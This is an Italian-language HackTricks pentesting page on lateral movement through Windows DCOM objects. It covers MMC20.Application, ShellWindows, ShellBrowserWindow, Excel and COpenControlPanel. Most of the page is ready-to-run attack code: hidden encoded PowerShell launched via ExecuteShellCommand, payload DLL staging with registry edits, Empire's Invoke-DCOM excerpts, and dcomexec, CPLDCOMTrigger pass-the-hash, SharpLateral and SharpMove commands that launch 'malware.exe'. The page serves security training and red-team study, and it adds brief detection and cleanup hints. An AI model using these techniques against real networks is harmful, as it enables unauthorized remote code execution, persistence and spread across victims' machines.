# <span class="translation-source-anchor" id="dcom-exec"></span>Esecuzione DCOM

{{#include ../../banners/hacktricks-training.md}}

Il movimento laterale tramite DCOM è interessante perché riutilizza server COM esistenti esposti tramite RPC/DCOM, invece di creare un servizio o un'attività pianificata. In pratica, la connessione iniziale inizia di solito sulla porta TCP/135 e poi passa a porte RPC alte assegnate dinamicamente.

## <span class="translation-source-anchor" id="prerequisites--gotchas"></span>Prerequisiti e avvertenze

- Di solito è necessario disporre di un contesto di amministratore locale sul sistema di destinazione e il server COM remoto deve consentire l'avvio e l'attivazione remoti.
- Dal **14 marzo 2023**, Microsoft applica il rafforzamento di DCOM nei sistemi supportati. I client meno recenti che richiedono un livello di autenticazione basso per l'attivazione possono non funzionare, a meno che non negozino almeno `RPC_C_AUTHN_LEVEL_PKT_INTEGRITY`. Nei client Windows moderni il livello viene solitamente aumentato automaticamente, quindi gli strumenti attuali in genere continuano a funzionare.<sup>[[3]](#references)</sup>
- L'esecuzione manuale o tramite script di DCOM richiede in genere la porta TCP/135 e l'intervallo di porte RPC dinamiche del sistema di destinazione. Se usi `dcomexec.py` di Impacket e vuoi ricevere l'output dei comandi, di solito ti serve anche l'accesso SMB a `ADMIN$` (o a un'altra condivisione con permessi di lettura e scrittura).
- Se RPC/DCOM funziona ma SMB è bloccato, `dcomexec.py -nooutput` può comunque essere utile per eseguire comandi senza output.

Controlli rapidi:

```bash
# Enumerate registered DCOM applications
Get-CimInstance Win32_DCOMApplication | Select-Object AppID, Name

# Useful to inspect firewall/RPC issues
Test-NetConnection -ComputerName 10.10.10.10 -Port 135
```

## MMC20.Application

Per ulteriori informazioni su questa tecnica, consulta il [post originale su MMC20.Application](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/).<sup>[[1]](#references)</sup>

Gli oggetti Distributed Component Object Model (DCOM) offrono interessanti possibilità per interagire con gli oggetti in rete. Microsoft fornisce documentazione completa sia per DCOM sia per Component Object Model (COM), disponibile [qui per DCOM](https://msdn.microsoft.com/en-us/library/cc226801.aspx) e [qui per COM](<https://msdn.microsoft.com/en-us/library/windows/desktop/ms694363(v=vs.85).aspx>). È possibile recuperare un elenco delle applicazioni DCOM usando il comando PowerShell:

```bash
Get-CimInstance Win32_DCOMApplication
```

L'oggetto COM [MMC Application Class (MMC20.Application)](https://technet.microsoft.com/en-us/library/cc181199.aspx) consente di eseguire script per le operazioni degli snap-in MMC. In particolare, questo oggetto include un metodo `ExecuteShellCommand` in `Document.ActiveView`. Puoi trovare [qui](<https://msdn.microsoft.com/en-us/library/aa815396(v=vs.85).aspx>) ulteriori informazioni su questo metodo. Verifica che sia in esecuzione:<sup>[[6]](#references)</sup>

Questa funzionalità consente di eseguire comandi in rete tramite un'applicazione DCOM. Per interagire da remoto con DCOM come amministratore, puoi usare PowerShell nel modo seguente:

```bash
[activator]::CreateInstance([type]::GetTypeFromProgID("<DCOM_ProgID>", "<IP_Address>"))
```

Questo comando si connette all'applicazione DCOM e restituisce un'istanza dell'oggetto COM. È quindi possibile invocare il metodo ExecuteShellCommand per eseguire un processo sull'host remoto. La procedura prevede i passaggi seguenti:

Verifica i metodi:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView | Get-Member
```

Ottieni RCE:

```bash
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "10.10.10.10"))
$com.Document.ActiveView.ExecuteShellCommand(
    "cmd.exe",
    $null,
    "/c powershell -NoP -W Hidden -Enc <B64>",
    "7"
)
```

L'ultimo argomento specifica lo stile della finestra. `7` mantiene la finestra ridotta a icona. In genere, l'esecuzione tramite MMC avvia il payload in un processo remoto `mmc.exe`, a differenza degli oggetti basati su Explorer descritti di seguito.

## <span class="translation-source-anchor" id="shellwindows--shellbrowserwindow"></span>ShellWindows e ShellBrowserWindow

**Per ulteriori informazioni su questa tecnica, consulta il post originale [https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)**<sup>[[2]](#references)</sup>

L'oggetto **MMC20.Application** è stato osservato senza un valore `LaunchPermission` specifico dell'applicazione.<sup>[[2]](#references)</sup> Questo non concede di per sé l'accesso: COM controlla l'ACL `DefaultLaunchPermission` del computer e, se applicabili, le restrizioni di avvio/accesso a livello di computer.<sup>[[9]](#references)[[10]](#references)</sup> Per ulteriori dettagli, è possibile consultare una discussione [qui](https://twitter.com/tiraniddo/status/817532039771525120); si consiglia inoltre di utilizzare OleView .NET di [@tiraniddo](https://twitter.com/tiraniddo) per filtrare gli oggetti privi di un'autorizzazione di avvio esplicita.

Due oggetti specifici, `ShellBrowserWindow` e `ShellWindows`, sono stati evidenziati perché privi di autorizzazioni di avvio esplicite.<sup>[[2]](#references)</sup> L'assenza del valore `LaunchPermission` in `HKCR:\AppID\{guid}` significa che non è presente un'ACL di avvio specifica dell'applicazione; ciò **non** significa che l'attivazione remota sia senza restrizioni.<sup>[[9]](#references)[[10]](#references)</sup>

Rispetto a `MMC20.Application`, questi oggetti sono spesso meno visibili dal punto di vista OPSEC, poiché sul sistema remoto il comando viene comunemente eseguito come processo figlio di `explorer.exe` anziché di `mmc.exe`.

### ShellWindows

Per `ShellWindows`, che non dispone di un ProgID, i metodi .NET `Type.GetTypeFromCLSID` e `Activator.CreateInstance` consentono di creare un'istanza dell'oggetto usando il relativo CLSID. Questo processo utilizza OleView .NET per recuperare il CLSID di `ShellWindows`. Una volta creata un'istanza, è possibile interagire tramite il metodo `WindowsShell.Item`, invocando metodi come `Document.Application.ShellExecute`.<sup>[[2]](#references)</sup>

Sono stati forniti comandi PowerShell di esempio per creare un'istanza dell'oggetto ed eseguire comandi da remoto:

```bash
# Example
$com = [Type]::GetTypeFromCLSID("<clsid>", "<IP>")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe", "/c calc.exe", "c:\windows\system32", $null, 0)
```

### ShellBrowserWindow

`ShellBrowserWindow` è simile, ma è possibile crearne direttamente un'istanza tramite il CLSID e passare a `Document.Application.ShellExecute`:

```bash
$com = [Type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880", "10.10.10.10")
$obj = [System.Activator]::CreateInstance($com)
$obj.Document.Application.ShellExecute(
    "cmd.exe",
    "/c whoami > C:\\Windows\\Temp\\dcom.txt",
    "C:\\Windows\\System32",
    $null,
    0
)
```

### <span class="translation-source-anchor" id="lateral-movement-with-excel-dcom-objects"></span>Movimento laterale con oggetti DCOM di Excel

È possibile ottenere un movimento laterale sfruttando gli oggetti DCOM di Excel. Per informazioni dettagliate, è consigliabile leggere la discussione sull'uso di Excel DDE per il movimento laterale tramite DCOM sul [blog di Cybereason](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom).<sup>[[5]](#references)</sup>

Il progetto Empire fornisce uno script PowerShell che mostra come utilizzare Excel per l'esecuzione di codice remoto (RCE) manipolando oggetti DCOM. Di seguito sono riportati estratti dello script disponibile nel [repository GitHub di Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1), che illustrano diversi metodi per sfruttare Excel per l'RCE:

```bash
# Detection of Office version
elseif ($Method -Match "DetectOffice") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $isx64 = [boolean]$obj.Application.ProductCode[21]
    Write-Host  $(If ($isx64) {"Office x64 detected"} Else {"Office x86 detected"})
}
# Registration of an XLL
elseif ($Method -Match "RegisterXLL") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $obj.Application.RegisterXLL("$DllPath")
}
# Execution of a command via Excel DDE
elseif ($Method -Match "ExcelDDE") {
    $Com = [Type]::GetTypeFromProgID("Excel.Application","$ComputerName")
    $Obj = [System.Activator]::CreateInstance($Com)
    $Obj.DisplayAlerts = $false
    $Obj.DDEInitiate("cmd", "/c $Command")
}
```

Ricerche recenti hanno ampliato questo ambito studiando il metodo `ActivateMicrosoftApp()` di `Excel.Application`. L'idea di fondo è che Excel possa tentare di avviare applicazioni Microsoft legacy come FoxPro, Schedule Plus o Project cercandole nel `PATH` del sistema. Se un operatore riesce a collocare un payload con uno dei nomi previsti in una posizione scrivibile inclusa nel `PATH` del sistema di destinazione, Excel lo eseguirà.<sup>[[4]](#references)</sup>

Requisiti per questa variante:

- Amministratore locale sul sistema di destinazione
- Excel installato sul sistema di destinazione
- Possibilità di scrivere un payload in una directory scrivibile nel `PATH` del sistema di destinazione

Esempio pratico di abuso della ricerca di FoxPro (`FOXPROW.exe`):

```bash
copy C:\Windows\System32\calc.exe \\192.168.52.100\c$\Users\victim\AppData\Local\Microsoft\WindowsApps\FOXPROW.exe
$com = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "192.168.52.100"))
$com.ActivateMicrosoftApp("5")
```

Se l'host che attacca non ha registrato localmente il ProgID `Excel.Application`, istanziare invece l'oggetto remoto tramite CLSID:

```bash
$com = [System.Activator]::CreateInstance([type]::GetTypeFromCLSID("00020812-0000-0000-C000-000000000046", "192.168.52.100"))
$com.Application.ActivateMicrosoftApp("5")
```

Valori di cui è stato osservato l'abuso nella pratica:

- `5` -> `FOXPROW.exe`
- `6` -> `WINPROJ.exe`
- `7` -> `SCHDPLUS.exe`

### <span class="translation-source-anchor" id="copencontrolpanel--loading-a-registered-control-panel-dll"></span>COpenControlPanel — caricamento di una DLL del Pannello di controllo registrata

La classe `COpenControlPanel` (CLSID `{06622D85-6856-4460-8DE1-A81921B41C4B}`) espone `IOpenControlPanel` (IID `{D11AD862-66DE-4DF4-BF6C-1F5621996AF1}`). Il suo metodo `Open()` fa sì che le DLL del Pannello di controllo registrate nella chiave `Control Panel\Cpls` vengano caricate da un `dllhost.exe` remoto. Nei sistemi testati, la classe non dispone di autorizzazioni esplicite di avvio/accesso, quindi eredita i criteri DCOM predefiniti (che normalmente richiedono privilegi di amministratore per l'attivazione remota). È sufficiente un nome di elemento casuale affinché `Open()` elabori le DLL registrate; il payload non deve avere l'estensione `.cpl`, ma deve essere una DLL valida per l'architettura corretta.<sup>[[7]](#references)</sup>

Questa primitiva **prepara e attiva**, non consente la sola esecuzione di comandi: prima copia una DLL sul sistema di destinazione e crea un valore `REG_EXPAND_SZ` che punta a essa, poi attiva l'oggetto tramite DCOM. Per esempio, da un contesto Windows amministrativo:<sup>[[7]](#references)</sup>

```cmd
copy payload.dll \\target\C$\Windows\Temp\panel.dll
reg.exe add "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /t REG_EXPAND_SZ /d "C:\Windows\Temp\panel.dll" /f
```

Il client pubblico [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger) implementa con Impacket la chiamata DCOM non documentata. È sufficiente fornire un nome arbitrario di elemento del Pannello di controllo; il client può segnalare un errore RPC anche se `dllhost.exe` ha caricato la DLL.<sup>[[8]](#references)</sup>

```bash
git clone https://github.com/klsecservices/CPLDCOMTrigger
cd CPLDCOMTrigger
python3 CPLTrig.py 'DOMAIN/user:password@target' -cpl random

# Pass-the-hash and Kerberos are also implemented
python3 CPLTrig.py 'DOMAIN/user@target' -hashes ':NTHASH' -cpl random
python3 CPLTrig.py 'DOMAIN/user@target.domain.local' -aesKey AES_KEY_HEX -dc-ip 10.10.10.10 -cpl random
```

Dal punto di vista operativo, questo percorso richiede anche un canale di scrittura dei file e l'accesso al registro remoto, quindi è più rumoroso di `MMC20`/`ShellWindows`. Crea un effetto collaterale di persistenza, perché l'apertura successiva del Pannello di controllo può caricare di nuovo la stessa voce. Rimuovi il valore dopo l'esecuzione e cerca valori inattesi in `Control Panel\Cpls` insieme a caricamenti insoliti di DLL in `dllhost.exe`.<sup>[[7]](#references)</sup>

```cmd
reg.exe delete "\\target\HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls" /v Updater /f
del \\target\C$\Windows\Temp\panel.dll
```

### <span class="translation-source-anchor" id="automation-tools-for-lateral-movement"></span>Strumenti di automazione per il movimento laterale

Vengono messi in evidenza due strumenti per automatizzare queste tecniche:

- **Invoke-DCOM.ps1**: uno script PowerShell fornito dal progetto Empire che semplifica l'invocazione di diversi metodi per eseguire codice su macchine remote. Lo script è disponibile nel repository GitHub di Empire.

- **SharpLateral**: uno strumento progettato per eseguire codice da remoto, utilizzabile con il comando:

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- [SharpMove](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```

## <span class="translation-source-anchor" id="automatic-tools"></span>Strumenti automatici

- Lo script PowerShell [**Invoke-DCOM.ps1**](https://github.com/EmpireProject/Empire/blob/master/data/module_source/lateral_movement/Invoke-DCOM.ps1) consente di invocare facilmente tutti i metodi descritti per eseguire codice su altre macchine.
- Puoi usare `dcomexec.py` di Impacket per eseguire comandi su sistemi remoti tramite DCOM. Le versioni attuali supportano `ShellWindows`, `ShellBrowserWindow` e `MMC20` e usano `ShellWindows` come impostazione predefinita.

```bash
dcomexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Pick the object explicitly
dcomexec.py -object MMC20 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c whoami"

# Blind execution when SMB/output retrieval is not available
dcomexec.py -object ShellBrowserWindow -nooutput 'DOMAIN'/'USER':'PASSWORD'@'target_ip' "cmd.exe /c calc.exe"
```

- Puoi anche usare [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral.exe reddcom HOSTNAME C:\Users\Administrator\Desktop\malware.exe
```

- Potresti anche usare [**SharpMove**](https://github.com/0xthirteen/SharpMove)

```bash
SharpMove.exe action=dcom computername=remote.host.local command="C:\windows\temp\payload.exe\" method=ShellBrowserWindow amsi=true
```





## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Spostamento laterale usando l'oggetto COM MMC20.Application](https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/)
- [2] [Spostamento laterale tramite DCOM: secondo round](https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/)
- [3] [KB5004442—Gestire le modifiche per la vulnerabilità di aggiramento della funzionalità di sicurezza del server Windows DCOM (CVE-2021-26414)](https://support.microsoft.com/en-us/topic/kb5004442-manage-changes-for-windows-dcom-server-security-feature-bypass-cve-2021-26414-f1400b52-c141-43d2-941e-37ed901c769c)
- [4] [Spostamento laterale: sfruttare la potenza dell'applicazione Excel DCOM](https://specterops.io/blog/2023/10/30/lateral-movement-abuse-the-power-of-dcom-excel-application/)
- [5] [Sfruttare Excel DDE per lo spostamento laterale tramite DCOM](https://www.cybereason.com/blog/leveraging-excel-dde-for-lateral-movement-via-dcom)
- [6] [technet.microsoft.com - Classe applicazione MMC (MMC20.Application)](https://technet.microsoft.com/en-us/library/cc181199.aspx)
- [7] [Usare oggetti DCOM per l'esecuzione remota di comandi](https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/)
- [8] [CPLDCOMTrigger](https://github.com/klsecservices/CPLDCOMTrigger)
- [9] [Autorizzazione di avvio predefinita - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/com/defaultlaunchpermission)
- [10] [MS-DCOM: Appendice B, comportamento del prodotto - Microsoft Learn](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/acc42954-4073-4f05-b850-efd562022077)
{{#include ../../banners/hacktricks-training.md}}
